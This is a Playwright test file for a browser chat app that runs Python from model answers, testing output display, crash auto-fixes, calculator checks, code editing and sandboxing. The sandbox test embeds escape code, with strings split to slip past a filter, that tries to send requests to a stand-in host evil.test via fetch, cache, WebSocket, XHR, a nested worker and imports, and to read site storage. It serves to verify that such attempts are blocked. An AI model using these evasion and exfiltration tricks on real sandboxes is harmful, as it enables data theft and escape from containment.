import { expect, test, type Page } from "@playwright/test";
import { fact, lastMessage, modelReady, send, setup } from "./helpers";

// These run real Python (Pyodide) in the browser; the model is the test model.
test.setTimeout(90_000);

/** The messages of the last streamed request (the fix request, when there was one). */
async function lastStreamedRequest(page: Page): Promise<{ role: string; content: string }[]>
{
  return page.evaluate(() =>
  {
    const reqs = (window as unknown as { __fakeLLMRequests: { stream?: boolean; messages: { role: string; content: string }[] }[] }).__fakeLLMRequests;

    return reqs.filter((r) => r.stream === true).at(-1)!.messages;
  });
}

test("Python in an answer is run, its output shown under the code, and ▶ Run runs it again", async ({ page }) =>
{
  await setup(page, { settings: {}, replies: ["A loop:\n```python\nfor i in range(3):\n    print(i * 10)\n```\nIt prints multiples of 10."] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Show a loop");

  const reply = lastMessage(page);
  const output = reply.locator(".code-output");

  await expect(output.locator(".code-output-head")).toContainText("Output ✓ ran", { timeout: 60_000 });
  await expect(output.locator("pre")).toHaveText("0\n10\n20");
  await expect(fact(reply, "Code")).toHaveText("ran ✓ (1 block)");

  await reply.getByRole("button", { name: "▶ Run" }).click();
  await expect(reply.getByRole("button", { name: "▶ Run" })).toBeEnabled();
  await expect(reply.locator(".code-output pre")).toHaveText("0\n10\n20");
});

test("when Python can't load, the code shows as not run, not crashed, and the model isn't asked to fix it", async ({ page }) =>
{
  // The real failure: `npm install` not run, so /pyodide/pyodide.mjs is missing (2026-11-29).
  await page.route("**/pyodide/**", (route) => route.fulfill({ status: 404, body: "missing" }));
  await setup(page, { settings: {}, replies: ["Sure!\n```python\nprint(\"Hello, World!\")\n```"] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Write hello world in Python");

  const reply = lastMessage(page);
  const head = reply.locator(".code-output-head");

  await expect(head).toContainText("Not run: Python didn't load", { timeout: 60_000 });
  await expect(reply).not.toContainText("Crashed");
  await expect(reply).not.toContainText("first attempt");

  await reply.getByRole("button", { name: "▶ Run" }).click();
  await expect(reply.getByRole("button", { name: "▶ Run" })).toBeEnabled();
  await expect(head).toContainText("Not run: Python didn't load");
});

test("code that crashes goes back to the model with the error; the fixed answer replaces it, first attempt kept", async ({ page }) =>
{
  const broken = "Here:\n```python\ntotal = 0\nfor n in range(4):\n    total += n\nprint(totl)\n```";
  const fixed = "Here:\n```python\ntotal = 0\nfor n in range(4):\n    total += n\nprint(total)\n```";

  await setup(page, { settings: {}, replies: [broken, fixed] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Sum 0 to 3");

  const reply = lastMessage(page);

  await expect(fact(reply, "Code")).toHaveText("crashed, fixed after 1 try (1 block ran)", { timeout: 60_000 });
  await expect(reply.locator(".body .code-output pre")).toHaveText("6");
  await expect(reply.locator(".body")).toContainText("print(total)");

  // The model was shown its code and the real error.
  const fixRequest = await lastStreamedRequest(page);

  expect(fixRequest.at(-2)).toEqual({ role: "assistant", content: broken });
  expect(fixRequest.at(-1)!.content).toContain("NameError: name 'totl' is not defined");

  // The broken version is still available.
  await reply.locator(".first-attempt summary").click();
  await expect(reply.locator(".first-attempt-reason")).toHaveText("Its code crashed: NameError: name 'totl' is not defined. Did you mean: 'total'?");
  await expect(reply.locator(".first-attempt-body")).toContainText("print(totl)");
  await expect(reply.locator(".facts-panel summary")).toContainText("code fixed");
});

test("wrong arithmetic is corrected by the model with the calculator's numbers, and the correction is shown", async ({ page }) =>
{
  await setup(page, { settings: {}, replies: ["17 × 23 = 381, so the total is 381.", "17 × 23 = 391, so the total is 391."] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "What is 17 times 23?");

  const reply = lastMessage(page);

  await expect(reply.locator(".check-line")).toHaveText("⚠ Corrected: 17 × 23 is 391, not 381 (calculator).");
  await expect(reply.locator(".body")).toHaveText("17 × 23 = 391, so the total is 391.");
  await expect(fact(reply, "Math")).toHaveText("1 corrected (calculator)");
  expect((await lastStreamedRequest(page)).at(-1)!.content).toContain("- 17 × 23 = 391 (your answer says 381)");
});

test("correct arithmetic gets a quiet check mark; both checks can be turned off", async ({ page }) =>
{
  await setup(page, { settings: { checkMath: false, runPython: false }, replies: ["2 + 2 = 5\n```python\nprint(1)\n```", "6 × 7 = 42."] });
  await page.goto("/");
  await modelReady(page);

  // Off: nothing is checked or run, and there's no ▶ Run button.
  await send(page, "Add");
  await expect(fact(lastMessage(page), "Model")).toHaveCount(1);
  await expect(lastMessage(page).locator(".check-line, .code-output, .run-btn")).toHaveCount(0);

  // On: a correct calculation gets a check mark.
  await page.locator("#settingsButton").click();
  await page.locator("#checkMath").check();
  await page.keyboard.press("Escape");
  await send(page, "Multiply");
  await expect(lastMessage(page).locator(".check-line")).toHaveText("✓ Math checked: 1 calculation matches a calculator.");
});

test("code can be edited and run as edited; the edit and its output survive a reload, and Reset brings back the original", async ({ page }) =>
{
  await setup(page, { settings: {}, replies: ["A loop:\n```python\nfor i in range(3):\n    print(i)\n```"] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Show a loop");

  const reply = lastMessage(page);
  const code = reply.locator(".code-block");

  await expect(code.locator(".code-output pre")).toHaveText("0\n1\n2", { timeout: 60_000 });

  // Edit: the code becomes an editor with line numbers; replace it and run with Ctrl/Cmd+Enter.
  await code.getByRole("button", { name: "Edit" }).click();

  const editor = code.getByRole("textbox", { name: "Code editor" });

  await expect(code.locator(".cm-lineNumbers")).toBeVisible();
  await editor.press("ControlOrMeta+a");
  await editor.press("Delete");
  await editor.pressSequentially("print('edited')");
  await editor.press("ControlOrMeta+Enter");

  await expect(code.locator(".code-output pre")).toHaveText("edited");
  await expect(code.locator(".code-edited")).toBeVisible();
  await expect(code.locator("pre code")).toHaveText("print('edited')");

  // Saved with the chat: still edited after a reload, with its output, and runs as edited.
  await page.reload();
  await modelReady(page);

  const reloaded = lastMessage(page).locator(".code-block");

  await expect(reloaded.locator("pre code")).toHaveText("print('edited')");
  await expect(reloaded.locator(".code-output pre")).toHaveText("edited");

  // Changing the code again drops the old output until it's run.
  await reloaded.getByRole("button", { name: "Edit" }).click();
  await reloaded.getByRole("textbox", { name: "Code editor" }).press("ControlOrMeta+End");
  await reloaded.getByRole("textbox", { name: "Code editor" }).pressSequentially("\nprint('again')");
  await reloaded.getByRole("button", { name: "Done" }).click();
  await page.reload();
  await modelReady(page);

  const changed = lastMessage(page).locator(".code-block");

  await expect(changed.locator(".code-output")).toHaveCount(0);
  await changed.getByRole("button", { name: "▶ Run" }).click();
  await expect(changed.locator(".code-output pre")).toHaveText("edited\nagain");

  // Reset: back to the model's code, no "edited" label.
  await changed.getByRole("button", { name: "Reset" }).click();
  await expect(changed.locator("pre code")).toHaveText("for i in range(3):\n    print(i)");
  await expect(changed.locator(".code-edited")).toBeHidden();
  await expect(changed.getByRole("button", { name: "Reset" })).toBeHidden();
});

test("Escape or Done keeps the edit; an unchanged edit isn't marked as edited", async ({ page }) =>
{
  await setup(page, { settings: {}, replies: ["```python\nprint(1)\n```"] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Print one");

  const code = lastMessage(page).locator(".code-block");

  await code.getByRole("button", { name: "Edit" }).click();
  await code.getByRole("button", { name: "Done" }).click();
  await expect(code.locator(".code-edited")).toBeHidden();

  await code.getByRole("button", { name: "Edit" }).click();
  await code.getByRole("textbox", { name: "Code editor" }).press("End");
  await code.getByRole("textbox", { name: "Code editor" }).pressSequentially(" # two");
  await code.getByRole("textbox", { name: "Code editor" }).press("Escape");
  await expect(code.locator("pre code")).toHaveText("print(1) # two");
  await expect(code.locator(".code-edited")).toBeVisible();
});

test("a crash offers \"Ask about this error\", which sends the code as edited and the error to the model in one click", async ({ page }) =>
{
  await setup(page, { settings: {}, replies: ["```python\nprint(1)\n```", "You misspelled total.\n```python\nprint('fixed')\n```"] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Print one");

  const code = lastMessage(page).locator(".code-block");

  await expect(code.locator(".code-output pre")).toHaveText("1", { timeout: 60_000 });
  await expect(code.getByRole("button", { name: "Ask about this error" })).toHaveCount(0);

  // Break it, run it: the crash offers the button.
  await code.getByRole("button", { name: "Edit" }).click();
  await code.getByRole("textbox", { name: "Code editor" }).press("ControlOrMeta+a");
  await code.getByRole("textbox", { name: "Code editor" }).pressSequentially("print(totl");
  await code.getByRole("textbox", { name: "Code editor" }).press("ControlOrMeta+Enter");
  await expect(code.locator(".code-output-head")).toContainText("✗ Crashed");
  await expect(code.getByRole("button", { name: "Ask about this error" })).toHaveClass(/fresh/); // fades in and pulses
  await code.getByRole("button", { name: "Ask about this error" }).click();

  // Sent right away: the question, with the edited code and the error attached.
  const question = page.locator(".msg.user").last();

  await expect(question).toContainText("My code crashed. What's wrong, and how do I fix it?");
  await expect(question.locator(".att-chip")).toContainText("My code and error");
  await expect(lastMessage(page)).toContainText("You misspelled total.");

  const sent = (await lastStreamedRequest(page)).at(-1)!.content;

  // The question's attachment is the app's own error report, not pasted text, so the answer's code still runs automatically.
  await expect(lastMessage(page).locator(".code-output pre")).toHaveText("fixed", { timeout: 60_000 });
  expect(sent).toContain("print(totl)");
  expect(sent).toContain("NameError: name 'totl' is not defined");

  // After a reload the saved crash still offers the button, without the animation.
  await page.reload();
  await modelReady(page);
  await expect(page.getByRole("button", { name: "Ask about this error" })).toBeVisible();
  await expect(page.getByRole("button", { name: "Ask about this error" })).not.toHaveClass(/fresh/);
});

test("code from answers can't send data anywhere or touch the site's storage, even when written to slip past the pre-run filter", async ({ page, baseURL }) =>
{
  // The escape attempts that worked before the sandbox (2026-11-30), plus every other kind of request.
  // The nested worker matters most: its network APIs are the browser's originals (nothing replaced),
  // so only the sandbox's security policy can stop it.
  const escape = String.raw`
js = __import__("j" + "s")
ffi = __import__("pyodide.ffi", fromlist=["to_js"])
asyncio = __import__("asyncio")
U = "ht" + "tp://evil.test/"
W = "w" + "s://evil.test/"

async def attempt(name, step):
    try:
        print(name, "->", await step())
    except Exception as e:
        print(name, "-> blocked")

async def fetch_it():
    return await js.fetch(U + "fetch")

async def cache_add():
    c = await getattr(js.caches, "op" + "en")("probe")
    await c.add(U + "cache")
    return "sent"

async def nested_worker():
    src = ";".join([
        "fet" + "ch('" + U + "w-fetch').catch(()=>{})",
        "try{new WebSocket('" + W + "w-ws')}catch(e){}",
        "try{const x=new XMLHttpRequest();x['op'+'en']('GET','" + U + "w-xhr');x.send()}catch(e){}",
        "try{new EventSource('" + U + "w-events')}catch(e){}",
        "try{importScripts('" + U + "w-script.js')}catch(e){}",
        "im" + "port('" + U + "w-module.js').catch(()=>{})",
    ])
    blob = js.Blob.new(ffi.to_js([src]), ffi.to_js({"type": "text/javascript"}, dict_converter=js.Object.fromEntries))
    js.Worker.new(js.URL.createObjectURL(blob))
    await asyncio.sleep(1.5)
    return "started"

async def script_import():
    return await js.eval("im" + "port('" + U + "module.js')")

async def read_models():
    return list(await js.caches.keys())

async def open_db():
    return getattr(js.indexedDB, "op" + "en")("computer-query-dev").readyState

await attempt("fetch", fetch_it)
await attempt("cache", cache_add)
await attempt("worker", nested_worker)
await attempt("import", script_import)
await attempt("models", read_models)
await attempt("dev data", open_db)
`;
  const appOrigin = new URL(baseURL!).origin;
  const isOutside = (url: string): boolean => /^(https?|wss?):/.test(url) && new URL(url).origin !== appOrigin;
  const leaked: string[] = [];
  const blockedBy: string[] = [];

  // Every request from the page, the sandbox frame and any worker. One that completes, or reaches the
  // network (the route below), leaked. Attempts the browser stops are reported as failed, with the reason.
  page.context().on("requestfinished", (r) =>
  {
    if (isOutside(r.url())) leaked.push(r.url());
  });
  page.context().on("requestfailed", (r) =>
  {
    if (isOutside(r.url())) blockedBy.push(r.failure()?.errorText ?? "");
  });
  await page.context().route(/evil\.test/, (route) =>
  {
    leaked.push(route.request().url());

    return route.fulfill({ status: 200, body: "ok" });
  });
  await setup(page, { settings: {}, replies: ["```python\n" + escape + "\n```"] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Try to escape");

  const output = lastMessage(page).locator(".code-output pre");

  await expect(output).toContainText("dev data ->", { timeout: 60_000 });
  await expect(output).toContainText("fetch -> blocked");
  await expect(output).toContainText("cache -> blocked");
  await expect(output).toContainText("import -> blocked");
  await expect(output).toContainText("models -> blocked");
  await expect(output).toContainText("dev data -> blocked");
  expect(leaked).toEqual([]);
  // The nested worker's attempts are stopped by the sandbox's security policy itself.
  expect(blockedBy.length).toBeGreaterThan(0);
  expect(blockedBy.every((reason) => reason === "csp")).toBe(true);
});

test("a block that ran after other blocks in the same answer says so", async ({ page }) =>
{
  await setup(page, { settings: {}, replies: ["First:\n```python\nx = 2\nprint(x)\n```\nThen:\n```python\nprint(x * 21)\n```"] });
  await page.goto("/");
  await modelReady(page);
  await send(page, "Two steps");

  const [first, second] = [lastMessage(page).locator(".code-block").nth(0), lastMessage(page).locator(".code-block").nth(1)];

  await expect(second.locator(".code-output pre")).toHaveText("42", { timeout: 60_000 });
  await expect(first.locator(".code-output-head")).not.toContainText("after");
  await expect(second.locator(".code-output-head")).toContainText("· after the Python block above");

  // ▶ Run on the second block runs the first one again first, and says so.
  await second.getByRole("button", { name: "▶ Run" }).click();
  await expect(second.getByRole("button", { name: "▶ Run" })).toBeEnabled();
  await expect(second.locator(".code-output-head")).toContainText("· after the Python block above");
});
